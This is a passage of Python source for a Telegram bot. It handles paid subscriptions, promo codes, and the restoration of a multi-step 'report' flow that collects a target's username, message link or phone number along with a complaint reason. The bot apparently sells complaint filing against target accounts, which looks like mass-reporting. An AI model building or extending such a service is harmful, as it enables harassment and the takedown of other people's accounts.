    if not ADMIN_ID or cb.from_user.id != int(ADMIN_ID):
        await cb.answer("⛔️", show_alert=True)
        return
    _, _, uid_s, pk = cb.data.split(":")
    pk = plan_key(pk)
    if pk not in SUB_PLANS:
        await cb.answer("❌", show_alert=True)
        return
    uid = int(uid_s)
    subs = load_subs()
    try:
        activate_plan(subs, uid, pk)
    except ValueError as ve:
        if "premium_requires_base" in str(ve):
            await cb.answer("❌ Нельзя: сначала нужна базовая подписка", show_alert=True)
            return
        raise
    pend = load_ct_pending()
    _rec_amt = float((pend.get(str(uid)) or {}).get("amount", 0))
    bump_pay_stats(uid, pk, "cloudtips", _rec_amt, "RUB")
    pend.pop(str(uid), None)
    save_ct_pending(pend)
    s, until = sub_quality(subs, uid)
    try:
        await cb.bot.send_message(
            uid,
            _cx(bq(f"<b>{NAME}</b> — оплата подтверждена ✅")
                + f"\n\n✅ Подписка: <b>{s}</b> ({until})\nМожно пользоваться!"),
            parse_mode=ParseMode.HTML)
    except Exception:
        pass
    await push_send_log(
        "Оплата (Cloudtips)",
        [f"✅ <code>{uid}</code> — план <b>{pk}</b> выдан"])
    await cb.message.edit_text(_cx(f"✅ Выдано: план <b>{pk}</b> → <code>{uid}</code>"),
                               parse_mode=ParseMode.HTML)
    await cb.answer()


@router.callback_query(F.data.startswith("sub:ctno:"))
async def sub_ct_no(cb: CallbackQuery, state: FSMContext):
    """Admin rejects cloudtips claim."""
    if not ADMIN_ID or cb.from_user.id != int(ADMIN_ID):
        await cb.answer("⛔️", show_alert=True)
        return
    _, _, uid_s, pk = cb.data.split(":")
    uid = int(uid_s)
    pend = load_ct_pending()
    pend.pop(str(uid), None)
    save_ct_pending(pend)
    await push_send_log(
        "Заявка Cloudtips",
        [f"❌ отказ: <code>{uid}</code> — план {pk}"])
    await cb.message.edit_text(_cx(f"❌ Отклонено: <code>{uid}</code> ({pk})"),
                               parse_mode=ParseMode.HTML)
    await cb.answer()


@router.callback_query(F.data.startswith("sub:cc:"))
async def sub_cryptobot_check(cb: CallbackQuery, state: FSMContext):
    """sub:cc:<invoice_id>:<plan> — poll CryptoBot invoice status."""
    if _pilot_only(cb):
        await cb.answer("⚠️ Метод ещё на тесте", show_alert=True)
        return
    parts = cb.data.split(":")
    inv_id, pk = parts[2], parts[3]
    pk = plan_key(pk)
    if not SUB_PLANS.get(pk):
        await cb.answer("❌", show_alert=True)
        return
    try:
        res = await cryptobot_api("getInvoices", {"invoice_ids": inv_id})
    except Exception as e:
        log.error("cryptobot status failed: %s", e)
        await cb.answer("❌ Сервис оплаты недоступен", show_alert=True)
        return
    items = res.get("items") or []
    status = (items[0].get("status") or "") if items else ""
    if status == "paid":
        subs = load_subs()
        try_activate_plan(subs, cb.from_user.id, pk)
        s, until = sub_quality(subs, cb.from_user.id)
        await cb.answer("✅ Оплата прошла, подписка активна!", show_alert=True)
        caption = (
            bq(f"<b>{NAME}</b>  —  Подписка ок")
            + f"\n\n✅ Состояние: <b>{s}</b> ({until})\nМожно пользоваться!"
        )
        await ui_edit(cb.message, _cx(caption), InlineKeyboardMarkup(inline_keyboard=[
                [_btn(text="⬅️ Назад", callback_data="back:home")],
            ]))
        await push_send_log(
            "Оплата (CryptoBot)",
            [f"✅ <code>{cb.from_user.id}</code> — план <b>{pk}</b>"
             f" invoice <code>{inv_id}</code>"])
    else:
        await cb.answer(f"⏳ статус: {status or 'не найден'}", show_alert=True)


@router.pre_checkout_query()
async def pre_checkout(q: PreCheckoutQuery):
    """Stars invoices are issued per user+plan; nothing else to verify
    server-side — approve within the 10s deadline."""
    await q.answer(ok=True)


@router.message(F.successful_payment)
async def on_successful_payment(msg: Message):
    sp = msg.successful_payment
    payload = sp.invoice_payload or ""
    try:
        kind, pk, uid_s = payload.split(":")
        uid = int(uid_s)
    except Exception:
        log.warning("stars payload broken: %r", payload)
        await msg.answer("⚠️ Платёж принят, но план не распознан — напиши админу.")
        return
    pk = plan_key(pk)
    subs = load_subs()
    if pk in SUB_PLANS:
        subs = load_subs()
        try:
            activate_plan(subs, uid, pk)
        except ValueError as ve:
            if "premium_requires_base" in str(ve):
                await msg.answer(
                    _cx(bq(f"<b>{NAME}</b>  —  ⚠️ Премиум недоступен")
                        + "\n\nСначала нужна базовая подписка. "
                        "После её покупки премиум станет доступен."),
                    parse_mode=ParseMode.HTML)
                return
            raise
        bump_pay_stats(uid, pk, "stars",
                       float(sp.total_amount or 0), "XTR")
        commit_file_to_repo("pay_stats.json", "pay stats: stars", cooldown=0)
    try:
        s, until = sub_quality(subs, uid)
        await msg.answer(
            _cx(
            bq(f"<b>{NAME}</b>  —  ⭐ Подписка ок")
            + f"\n\n✅ Состояние: <b>{s}</b> ({until})\nМожно пользоваться!"),
            parse_mode=ParseMode.HTML)
    except Exception:
        pass
    log.info("stars paid: uid=%s plan=%s charge=%s amount=%s",
             uid, pk, sp.telegram_payment_charge_id, sp.total_amount)
    await push_send_log(
        "Оплата (Telegram Stars)",
        [f"✅ <code>{uid}</code> — план <b>{pk}</b>",
         f"⭐ {sp.total_amount} | charge <code>{sp.telegram_payment_charge_id}</code>"])
    set_current_user(f"( stars plan {pk} )")


@router.callback_query(F.data.startswith("sub:check"))
async def sub_check(cb: CallbackQuery, state: FSMContext):
    parts = cb.data.split(":")
    subs = load_subs()
    if len(parts) == 3:
        inv_id = parts[2]
        data = await state.get_data()
        pend = data.get("pend", {})
        info = pend.get(inv_id)
        if not info:
            info = {"user": cb.from_user.id, "plan": None, "ts": 0}
        try:
            j = await xrocket_get_invoice(inv_id)
        except Exception as e:
            log.error("xrocket status failed: %s", e)
            await cb.answer("\u274c \u0421\u0435\u0440\u0432\u0438\u0441 \u043d\u0435\u0434\u043e\u0441\u0442\u0443\u043f\u0435\u043d", show_alert=True)
            return
        status = (j.get("status") or "").lower()
        plan_key = info.get("plan")
        pay_user = info.get("user", cb.from_user.id)
        d = j.get("data") or {}
        if isinstance(d, dict) and d.get("kind") == "sub":
            if d.get("plan") in SUB_PLANS:
                plan_key = d["plan"]
            try:
                pay_user = int(d.get("tgId") or pay_user)
            except (TypeError, ValueError):
                pass
        if status in ("paid", "confirmed", "success", "completed"):
            if plan_key and SUB_PLANS.get(plan_key):
                try_activate_plan(subs, pay_user, plan_key)
                bump_pay_stats(pay_user, plan_key, "xrocket",
                               float(SUB_PLANS[plan_key].get("price", 0)),
                               "USDT")
            await cb.answer("\u2705 \u041e\u043f\u043b\u0430\u0442\u0430 \u043f\u0440\u043e\u0448\u043b\u0430, \u043f\u043e\u0434\u043f\u0438\u0441\u043a\u0430 \u0430\u043a\u0442\u0438\u0432\u043d\u0430!", show_alert=True)
            s, until = sub_quality(subs, pay_user)
            caption = (
                bq(f"<b>{NAME}</b>  \u2014  \u041f\u043e\u0434\u043f\u0438\u0441\u043a\u0430 \u043e\u043a")
                + f"\n\n\u2705 \u0421\u043e\u0441\u0442\u043e\u044f\u043d\u0438\u0435: <b>{s}</b> ({until})\n"
                + "\u041c\u043e\u0436\u043d\u043e \u043f\u043e\u043b\u044c\u0437\u043e\u0432\u0430\u0442\u044c\u0441\u044f!"
            )
            await ui_edit(cb.message, _cx(caption), InlineKeyboardMarkup(inline_keyboard=[
                                              [_btn(text="⬅️ \u041d\u0430\u0437\u0430\u0434", callback_data="back:home")],
                                          ]))
            return
        await cb.answer(f"\u23f3 \u0441\u0442\u0430\u0442\u0443\u0441: {status or 'unknown'}", show_alert=True)
    else:
        subs = load_subs()
        s, until = sub_quality(subs, cb.from_user.id)
        if s in ("admin", "forever", "active", "premium"):
            await cb.answer(f"\u2705 \u043f\u043e\u0434\u043f\u0438\u0441\u043a\u0430 \u043e\u043a: {until}", show_alert=True)
        else:
            await cb.answer("\u23f3 \u043e\u043f\u043b\u0430\u0442\u0430 \u043d\u0435 \u043d\u0430\u0439\u0434\u0435\u043d\u0430", show_alert=True)


@router.callback_query(F.data == "menu:subs")
async def menu_subs(cb: CallbackQuery, state: FSMContext):
    await sub_shop(cb, state)
# ── stale ───────────────────────────────────────────────
_REPORT_CB_RE = re.compile(
    r"^(method:[a-z]+|reason:[a-z_]+|cmt:(auto|custom|back)|bot:tpl|skip_comment|confirm:(yes|no))$")


def _fsm_state_str(v) -> str:
    s = str(v or "")
    m = re.match(r"^<State '([^']+)'>$", s)
    return m.group(1) if m else s


async def _fsm_last_entry(uid: int):
    """The user's latest persisted FSM entry: repo file first, store doc second."""
    try:
        if FSM_FILE.exists():
            j = json.loads(FSM_FILE.read_text(encoding="utf-8"))
            for e in j.get("entries", []):
                if e.get("user_id") == uid and _fsm_state_str(e.get("state")).startswith("Report:"):
                    return e
    except Exception:
        pass
    try:
        fid = (store._INDEX.get("fsm") or {}).get("file_id")
        if fid:
            txt = await store._tg_read("fsm", fid)
            if txt:
                j = json.loads(txt)
                for e in j.get("entries", []):
                    if e.get("user_id") == uid and _fsm_state_str(e.get("state")).startswith("Report:"):
                        return e
    except Exception:
        pass
    return None


async def _fsm_render_state(cb: CallbackQuery, e: dict) -> None:
    """Re-render the screen matching the restored state as a fresh message."""
    data = e.get("data") or {}
    st = _fsm_state_str(e.get("state"))
    try:
        if st == "Report:comment" and data.get("target"):
            await cb.message.answer(_cx(comment_step_text(data)),
                                    parse_mode=ParseMode.HTML,
                                    reply_markup=kb_comment_step())
        elif st == "Report:confirm" and data.get("target"):
            await cb.message.answer(_cx(summary_text(data)),
                                    parse_mode=ParseMode.HTML,
                                    reply_markup=kb_confirm())
        elif st == "Report:method":
            await cb.message.answer(_cx(bq(f"<b>{NAME}</b>  —  Метод жалобы")
                                        + "\n\nВыбери метод:"),
                                    parse_mode=ParseMode.HTML,
                                    reply_markup=kb_methods(uid=cb.from_user.id))
        elif st == "Report:reason":
            await cb.message.answer(_cx(bq(f"<b>{NAME}</b>  —  Причина")
                                        + "\n\nВыбери причину:"),
                                    parse_mode=ParseMode.HTML,
                                    reply_markup=kb_reasons(data.get("method") or ""))
        elif st == "Report:target":
            _hint = ("Пришли ссылку на сообщение."
                     if data.get("method") == "message" else
                     "Пришли юзернейм и номер: <code>@user +79991234567</code>."
                     if data.get("method") == "session" else
                     "Пришли ссылку на статью telegra.ph."
                     if data.get("method") == "telegraph" else
                     "Пришли юзернейм цели (<code>@name</code> или ссылку).")
            await cb.message.answer(_cx(bq(f"<b>{NAME}</b>  —  Цель")
                                        + "\n\n" + _hint),
                                    parse_mode=ParseMode.HTML)
        else:
            await cb.message.answer(_cx(bq(f"<b>{NAME}</b>")
                                        + "\n\nФлоу восстановлен — открой меню /start."),
                                    parse_mode=ParseMode.HTML)
    except Exception as e2:
        log.warning("fsm render failed: %s", e2)


# ── promo codes ─────────────────────────────────────────
PROMO_FILE = Path(__file__).parent / "promo.json"


def _promo_load() -> dict:
    try:
        d = json.loads(PROMO_FILE.read_text(encoding="utf-8"))
        if isinstance(d, dict) and isinstance(d.get("codes"), dict):
            return d
    except Exception:
        pass
    return {"codes": {}}


def _promo_save(d: dict) -> None:
    _atomic_write_text(PROMO_FILE, json.dumps(d, ensure_ascii=False, indent=1))
    try:
        commit_file_to_repo("promo.json", "promo update", cooldown=0)
    except Exception as e:
        log.warning("promo commit: %s", e)
    try:
        store.push_async("promo", PROMO_FILE.read_text(encoding="utf-8"), force=True)
    except Exception as e:
        log.warning("promo store push: %s", e)


def promo_create(code: str, kind: str, value: int, max_uses: int = 0,
                 expires: float = 0.0, note: str = "") -> tuple[bool, str]:
    code = (code or "").strip().upper()
    if not re.fullmatch(r"[A-Z0-9_-]{2,32}", code):
        return False, "код: 2–32 символа [A-Z0-9_-]"
    if kind not in ("days", "premium"):
        return False, "kind: days|premium"
    if kind == "days" and value < 1:
        return False, "дни >= 1"
    d = _promo_load()
    if code in d["codes"]:
        return False, "код уже существует"
    d["codes"][code] = {
        "kind": kind, "value": int(value), "max_uses": int(max_uses),
        "uses": 0, "used_by": [], "expires": float(expires or 0),
        "created": time.time(), "active": True, "note": note or "",
    }
    _promo_save(d)
    return True, code


def promo_redeem(user_id: int, code: str) -> tuple[bool, str]:
    code = (code or "").strip().upper()
    if not code:
        return False, "пустой код"
    d = _promo_load()
    c = d["codes"].get(code)
    if not c:
        return False, "код не найден"
    now = time.time()
    if not c.get("active", True):
        return False, "код отключён"
    if c.get("expires") and now > float(c["expires"]):
        return False, "код истёк"
    uid_s = str(user_id)
    if uid_s in (c.get("used_by") or []):
        return False, "уже использован"
    if c.get("max_uses") and int(c.get("uses") or 0) >= int(c["max_uses"]):
        return False, "лимит исчерпан"
    sq, _ = sub_quality(load_subs(), user_id)
    if sq in ("active", "forever", "admin"):
        return False, "у тебя уже есть подписка"

    kind = c.get("kind", "days")
    if kind == "days":
        days = int(c.get("value") or 0)
        subs = load_subs()
        rec = subs.setdefault(uid_s, {})
        if not rec.get("forever"):
            base = max(float(rec.get("until") or 0), now)
            rec["until"] = base + days * 86400
            save_subs(subs)
            persist_now("subs", f"promo {code} +{days}d for {user_id}")
        granted = f"+{days} дн."
    else:
        ok, err = try_activate_plan(load_subs(), user_id, "prem")
        if not ok:
            return False, ("премиум по промокоду требует активную базовую "
                           "подписку")
        granted = "премиум навсегда"

    c.setdefault("used_by", []).append(uid_s)
    c["uses"] = int(c.get("uses") or 0) + 1
    _promo_save(d)
    return True, granted


async def promo_notify_admin(user, code: str, granted: str) -> None:
    """Admin ping: who burned which code, how many activations are left."""
    if not ADMIN_ID:
        return
    try:
        c = (_promo_load().get("codes") or {}).get(code.strip().upper()) or {}
        lim = c.get("max_uses") or "∞"
        uname = (f"@{user.username}" if getattr(user, "username", None)
                 else "без username")
        await send_main(int(ADMIN_ID), _cx(
            bq(f"<b>{NAME}</b>  —  🎟 Промокод активирован")
            + f"\n\n👤 <b>Кто:</b> {html_mod.escape(user.full_name)} "
              f"({html_mod.escape(uname)})"
            + f"\n🆔 <code>{int(user.id)}</code>"
            + f"\n🎟 <b>Код:</b> "
              f"<code>{html_mod.escape(code.strip().upper())}</code>"
            + f"\n🎁 <b>Начислено:</b> {html_mod.escape(granted)}"
            + f"\n📊 <b>Активаций:</b> {c.get('uses', 0)} / {lim}"
            + f"\n🕒 {datetime.now().strftime('%d.%m.%Y %H:%M')}"),
            parse_mode=ParseMode.HTML)
    except Exception as e:
        log.warning("promo admin notify failed: %s", e)


# ── promo gate: the label has to sit in the profile NAME ───────────────────
PROMO_NICK_TAG = "@ArchV3Here"


def promo_nick_ok(user) -> bool:
    """True when the profile name carries the tag.

    Telegram usernames cannot contain '@', so first_name + last_name is the
    only field a user can paste the label into. Case and spaces are ignored:
    '@ArchV3Here', '@archv3here' and 'ArchV3Here' all pass."""
    if user is None:
        return False
    if user_is_admin(getattr(user, "id", 0)):
        return True          # owner keeps testing without the label
    name = " ".join(filter(None, [getattr(user, "first_name", "") or "",
                                  getattr(user, "last_name", "") or ""]))
    return "archv3here" in name.replace(" ", "").lower()


def promo_gate_text(user) -> str:
    name = " ".join(filter(None, [getattr(user, "first_name", "") or "",
                                  getattr(user, "last_name", "") or ""]))
    return (bq(f"<b>{NAME}</b> · 🎟 Промокод")
            + f"\n\nЧтобы активировать код, поставь в имя профиля метку "
              f"<code>{PROMO_NICK_TAG}</code>."
            + "\n\nTelegram → Настройки → Изменить профиль → Имя. Вставь "
              "метку, сохрани и проверь снова."
            + f"\n\nСейчас в имени: <code>{html_mod.escape(name or '—')}</code>")


def kb_promo_gate() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn(text="🔄 Проверить снова",
                              callback_data="promo:recheck")],
        [_btn(
            text="⬅️ Назад",
            callback_data="back:home")],
    ])


def promo_what(c: dict) -> str:
    return (f"+{c.get('value')} дн." if c.get("kind") == "days"
            else "премиум навсегда")


def promo_card_text(code: str, c: dict) -> str:
    lim = c.get("max_uses") or "∞"
    exp = (datetime.fromtimestamp(float(c["expires"])).strftime("%d.%m.%Y")
           if c.get("expires") else "бессрочно")
    state = "включён" if c.get("active", True) else "отключён"
    return (bq(f"<b>{NAME}</b> · 🎟 <code>{html_mod.escape(code)}</code>")
            + f"\n\n{state} · {promo_what(c)}"
            + f"\nактиваций: <b>{c.get('uses', 0)}</b> / {lim}"
            + f"\nдо: <b>{exp}</b>"
            + (f"\nзаметка: {html_mod.escape(c['note'])}" if c.get("note") else ""))


def promo_list_text() -> str:
    d = _promo_load()
    if not d["codes"]:
        return "промокодов нет"
    lines = []
    for code, c in sorted(d["codes"].items()):
        lim = c.get("max_uses") or "∞"
        state = "✅" if c.get("active", True) else "🚫"
        exp = (datetime.fromtimestamp(float(c["expires"])).strftime("%d.%m.%Y")
               if c.get("expires") else "—")
        lines.append(f"{state} <code>{html_mod.escape(code)}</code> · "
                     f"{promo_what(c)} · {c.get('uses', 0)}/{lim} · до {exp}")
    return "\n".join(lines)


class PromoFSM(StatesGroup):
    code = State()
    admin_code = State()
    admin_value = State()
    admin_max = State()


def kb_back_home() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[[_btn(
        text="⬅️ \u041d\u0430\u0437\u0430\u0434",
        callback_data="back:home")]])


def kb_back_profile() -> InlineKeyboardMarkup:
    """Promo lives inside the profile now, so its back button returns there
    instead of dropping the user on the main menu."""
    return InlineKeyboardMarkup(inline_keyboard=[[_btn(
        text="⬅️ \u041d\u0430\u0437\u0430\u0434",
        callback_data="menu:profile")]])


def kb_promo_panel() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn(text="🎟 Активировать", callback_data="menu:promo")],
        [_btn(text="➕ Код на дни", callback_data="promo:new:days"),
         _btn(text="💎 Код на премиум", callback_data="promo:new:prem")],
        [_btn(text="📋 Список", callback_data="promo:list"),
         _btn(text="⚙️ Управление", callback_data="promo:manage")],
        [_btn(text="⬅️ \u041d\u0430\u0437\u0430\u0434",
                              callback_data="back:home")],
    ])


def kb_promo_manage() -> InlineKeyboardMarkup:
    rows = []
    for code, c in sorted(_promo_load()["codes"].items()):
        lim = c.get("max_uses") or "∞"
        mark = "✅" if c.get("active", True) else "🚫"
        rows.append([_btn(
            text=f"{mark} {code} · {c.get('uses', 0)}/{lim}",
            callback_data=f"promo:card:{code}")])
    rows.append([_btn(text="⬅️ \u041d\u0430\u0437\u0430\u0434",
                                      callback_data="promo:admin")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


# user side: menu button → code → result
@router.callback_query(F.data == "menu:promo")
async def menu_promo(cb: CallbackQuery, state: FSMContext):
    sq, _ = sub_quality(load_subs(), cb.from_user.id)
    if sq in ("active", "forever", "admin"):
        await ui_edit(cb.message, _cx(
            bq(f"<b>{NAME}</b>  ·  Промокод")
            + "\n\n❌ У тебя уже есть активная подписка — промокод активировать нельзя."),
            kb_back_profile())
        await cb.answer()
        return
    await state.set_state(PromoFSM.code)
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b>  ·  Промокод")
                    + f"\n\nПришли код одним сообщением — начислю дни или "
                      f"премиум.\n\nМетка <code>{PROMO_NICK_TAG}</code> должна "
                      f"стоять в имени профиля."), kb_back_profile())
    await cb.answer()


@router.message(PromoFSM.code)
async def promo_code_msg(msg: Message, state: FSMContext):
    code = (msg.text or "").strip()
    if not promo_nick_ok(msg.from_user):
        await state.clear()
        await msg.answer(_cx(promo_gate_text(msg.from_user)),
                         parse_mode=ParseMode.HTML,
                         reply_markup=kb_promo_gate())
        return
    ok, info = promo_redeem(msg.from_user.id, code)
    await state.clear()
    if ok:
        await promo_notify_admin(msg.from_user, code, info)
    await msg.answer(
        _cx(bq(f"<b>{NAME}</b> · 🎟 Промокод")
            + ("\n\n✅ Активировано: <b>" + html_mod.escape(info) + "</b>"
               if ok else "\n\n🔴 " + html_mod.escape(info))),
        parse_mode=ParseMode.HTML, reply_markup=kb_back_profile())


@router.callback_query(F.data == "promo:recheck")
async def promo_recheck(cb: CallbackQuery, state: FSMContext):
    """Re-read the profile name after the user says they added the label."""
    sq, _ = sub_quality(load_subs(), cb.from_user.id)
    if sq in ("active", "forever", "admin"):
        await ui_edit(cb.message, _cx(
            bq(f"<b>{NAME}</b>  ·  Промокод")
            + "\n\n❌ У тебя уже есть активная подписка — промокод активировать нельзя."),
            kb_back_profile())
        await cb.answer()
        return
    if not promo_nick_ok(cb.from_user):
        await ui_edit(cb.message, _cx(promo_gate_text(cb.from_user)),
                      kb_promo_gate())
        await cb.answer("Метки в имени нет")
        return
    await state.set_state(PromoFSM.code)
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b>  ·  Промокод")
                    + "\n\nМетка есть. Пришли код одним сообщением."),
                  kb_back_profile())
    await cb.answer("Метка найдена")


# admin side: panel + creation wizard + management, all buttons
@router.callback_query(F.data == "promo:admin")
async def promo_admin_panel(cb: CallbackQuery, state: FSMContext):
    if not user_is_admin(cb.from_user.id):
        await cb.answer("⛔️", show_alert=True)
        return
    await state.clear()
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b> · 🎟 Промокоды")
                    + "\n\n" + promo_list_text()), kb_promo_panel())
    await cb.answer()


@router.callback_query(F.data == "promo:list")
async def promo_list_cb(cb: CallbackQuery):
    if not user_is_admin(cb.from_user.id):
        await cb.answer("⛔️", show_alert=True)
        return
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b> · 🎟 Промокоды")
                    + "\n\n" + promo_list_text()), kb_promo_panel())
    await cb.answer()


@router.callback_query(F.data == "promo:manage")
async def promo_manage_cb(cb: CallbackQuery):
    if not user_is_admin(cb.from_user.id):
        await cb.answer("⛔️", show_alert=True)
        return
    codes = _promo_load()["codes"]
    if not codes:
        await cb.answer("промокодов нет", show_alert=True)
        return
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b> · 🎟 Управление")
                    + "\n\nВыбери код:"), kb_promo_manage())
    await cb.answer()


@router.callback_query(F.data.startswith("promo:card:"))
async def promo_card_cb(cb: CallbackQuery):
    if not user_is_admin(cb.from_user.id):
        await cb.answer("⛔️", show_alert=True)
        return
    code = cb.data.split(":", 2)[2]
    c = _promo_load()["codes"].get(code)
    if not c:
        await cb.answer("код не найден", show_alert=True)
        return
    toggle = "Включить" if not c.get("active", True) else "Отключить"
    await ui_edit(cb.message, _cx(promo_card_text(code, c)), InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text=toggle, callback_data=f"promo:toggle:{code}")],
            [_btn(text="🗑 Удалить", callback_data=f"promo:del:{code}")],
            [_btn(text="⬅️ \u041d\u0430\u0437\u0430\u0434",
                                  callback_data="promo:manage")]]))
    try:
        await cb.answer()
    except Exception:
        pass


@router.callback_query(F.data.startswith("promo:toggle:"))
async def promo_toggle_cb(cb: CallbackQuery):
    if not user_is_admin(cb.from_user.id):
        await cb.answer("⛔️", show_alert=True)
        return
    code = cb.data.split(":", 2)[2]
    d = _promo_load()
    c = d["codes"].get(code)
    if not c:
        await cb.answer("код не найден", show_alert=True)
        return
    c["active"] = not c.get("active", True)
    _promo_save(d)
    await cb.answer("включён" if c["active"] else "отключён")
    await promo_card_cb(cb)


@router.callback_query(F.data.startswith("promo:del:"))
async def promo_del_ask(cb: CallbackQuery):
    if not user_is_admin(cb.from_user.id):
        await cb.answer("⛔️", show_alert=True)
        return
    code = cb.data.split(":", 2)[2]
    if code not in _promo_load()["codes"]:
        await cb.answer("код не найден", show_alert=True)
        return
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b> · 🎟 Удаление")
                    + f"\n\nУдалить <code>{html_mod.escape(code)}</code>? "
                      "Активации по нему больше не пройдут."), InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="Да, удалить", style="danger",
                                  callback_data=f"promo:delok:{code}")],
            [_btn(text="Отмена",
                                  callback_data=f"promo:card:{code}")]]))
    await cb.answer()


@router.callback_query(F.data.startswith("promo:delok:"))
async def promo_del_ok(cb: CallbackQuery):
    if not user_is_admin(cb.from_user.id):
        await cb.answer("⛔️", show_alert=True)
        return
    code = cb.data.split(":", 2)[2]
    d = _promo_load()
    if d["codes"].pop(code, None) is None:
        await cb.answer("код не найден", show_alert=True)
        return
    _promo_save(d)
    await cb.answer("удалён")
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b> · 🎟 Промокоды")
                    + f"\n\n🗑 <code>{html_mod.escape(code)}</code> удалён.\n\n"
                    + promo_list_text()), kb_promo_panel())


@router.callback_query(F.data.startswith("promo:new:"))
async def promo_new_cb(cb: CallbackQuery, state: FSMContext):
    if not user_is_admin(cb.from_user.id):
        await cb.answer("⛔️", show_alert=True)
        return
    kind = cb.data.split(":", 2)[2]
    if kind not in ("days", "premium"):
        await cb.answer()
        return
    await state.set_state(PromoFSM.admin_code)
    await state.update_data(kind=kind)
    await ui_edit(cb.message, _cx(bq(f"<b>{NAME}</b> · 🎟 Новый код")
                    + ("\n\nПришли <b>код</b> (2–32 символа, A-Z 0-9 _ -):"
                       if kind == "days" else
                       "\n\nПришли <b>код</b> на премиум (2–32 символа):")), kb_back_home())
    await cb.answer()


@router.message(PromoFSM.admin_code)
async def promo_new_code(msg: Message, state: FSMContext):
    if not user_is_admin(msg.from_user.id):
        await state.clear()
        return
    code = (msg.text or "").strip().upper()
    if not re.fullmatch(r"[A-Z0-9_-]{2,32}", code):
        await msg.answer(_cx("🔴 код: 2–32 символа [A-Z0-9_-]"),
                         parse_mode=ParseMode.HTML)
        return
    if code in _promo_load()["codes"]:
        await msg.answer(_cx("🔴 такой код уже есть"), parse_mode=ParseMode.HTML)
        return
    data = await state.get_data()
    kind = data.get("kind", "days")
    await state.update_data(code=code)
    if kind == "days":
        await state.set_state(PromoFSM.admin_value)
        await msg.answer(_cx(f"🎟 <code>{html_mod.escape(code)}</code>\n"
                             "Сколько дней даёт?"), parse_mode=ParseMode.HTML)
    else:
        await state.set_state(PromoFSM.admin_max)
        await msg.answer(_cx(f"🎟 <code>{html_mod.escape(code)}</code>\n"
                             "Лимит активаций (0 — без лимита):"),
                         parse_mode=ParseMode.HTML)


@router.message(PromoFSM.admin_value)
async def promo_new_value(msg: Message, state: FSMContext):
    if not user_is_admin(msg.from_user.id):
        await state.clear()
        return
    try:
        days = int((msg.text or "").strip())
        if days < 1:
            raise ValueError
    except ValueError:
        await msg.answer(_cx("🔴 нужно целое число дней >= 1"),
                         parse_mode=ParseMode.HTML)
        return
    await state.update_data(value=days)
    await state.set_state(PromoFSM.admin_max)
    await msg.answer(_cx(f"🎟 +{days} дн.\nЛимит активаций (0 — без лимита):"),
                     parse_mode=ParseMode.HTML)


@router.message(PromoFSM.admin_max)
async def promo_new_max(msg: Message, state: FSMContext):
    if not user_is_admin(msg.from_user.id):
        await state.clear()
        return
    raw = (msg.text or "").strip()
    if not raw.isdigit():
        await msg.answer(_cx("🔴 нужно число (0 — без лимита)"),
                         parse_mode=ParseMode.HTML)
        return
    data = await state.get_data()
    code = data.get("code") or ""
    kind = data.get("kind", "days")
    ok, info = promo_create(code, kind, int(data.get("value") or 0),
                            max_uses=int(raw))
    await state.clear()
    if not ok:
        await msg.answer(_cx(f"🔴 {html_mod.escape(info)}"),
                         parse_mode=ParseMode.HTML, reply_markup=kb_back_home())
        return
    c = _promo_load()["codes"].get(info) or {}
    await msg.answer(_cx(bq(f"<b>{NAME}</b> · 🎟 Код создан")
                         + "\n\n" + promo_card_text(info, c)),
                     parse_mode=ParseMode.HTML, reply_markup=kb_promo_panel())


# command aliases (kept for muscle memory)
@router.message(Command("promo"))
async def cmd_promo(msg: Message, state: FSMContext):
    parts = (msg.text or "").split(maxsplit=1)
    if len(parts) < 2:
        await state.set_state(PromoFSM.code)
        await msg.answer(_cx(bq(f"<b>{NAME}</b> · 🎟 Промокод")
                             + f"\n\nПришли код сообщением."
                               f"\n\nМетка <code>{PROMO_NICK_TAG}</code> должна "
                               f"стоять в имени профиля."),
                         parse_mode=ParseMode.HTML, reply_markup=kb_back_home())
        return
    if not promo_nick_ok(msg.from_user):
        await msg.answer(_cx(promo_gate_text(msg.from_user)),
                         parse_mode=ParseMode.HTML,
                         reply_markup=kb_promo_gate())
        return
    ok, info = promo_redeem(msg.from_user.id, parts[1])
    if ok:
        await promo_notify_admin(msg.from_user, parts[1], info)
    await msg.answer(
        _cx(bq(f"<b>{NAME}</b> · 🎟 Промокод")
            + ("\n\n✅ Активировано: <b>" + html_mod.escape(info) + "</b>"
               if ok else "\n\n🔴 " + html_mod.escape(info))),
        parse_mode=ParseMode.HTML, reply_markup=kb_back_home())


@router.message(Command("promo_list"))
async def cmd_promo_list(msg: Message):
    if not user_is_admin(msg.from_user.id):
        return
    await msg.answer(_cx(bq(f"<b>{NAME}</b> · 🎟 Промокоды")
                         + "\n\n" + promo_list_text()),
                     parse_mode=ParseMode.HTML, reply_markup=kb_promo_panel())


@router.message(Command("promo_create"))
async def cmd_promo_create(msg: Message):
    if not user_is_admin(msg.from_user.id):
        return
    await msg.answer(_cx(bq(f"<b>{NAME}</b> · 🎟 Промокоды")
                         + "\n\nСоздавай кнопками:"),
                     parse_mode=ParseMode.HTML, reply_markup=kb_promo_panel())


@router.message(Command("promo_revoke"))
async def cmd_promo_revoke(msg: Message):
    if not user_is_admin(msg.from_user.id):
        return
    parts = (msg.text or "").split()
    if len(parts) < 2:
        return
    d = _promo_load()
    code = parts[1].strip().upper()
    if code in d["codes"]:
        d["codes"][code]["active"] = False
        _promo_save(d)
        await msg.answer(_cx(f"🚫 <code>{html_mod.escape(code)}</code> отключён"),
                         parse_mode=ParseMode.HTML)
    else:
        await msg.answer(_cx("🔴 код не найден"), parse_mode=ParseMode.HTML)


@router.message(Command("promo_delete"))
async def cmd_promo_delete(msg: Message):
    if not user_is_admin(msg.from_user.id):
        return
    parts = (msg.text or "").split()
    if len(parts) < 2:
        return
    d = _promo_load()
    code = parts[1].strip().upper()
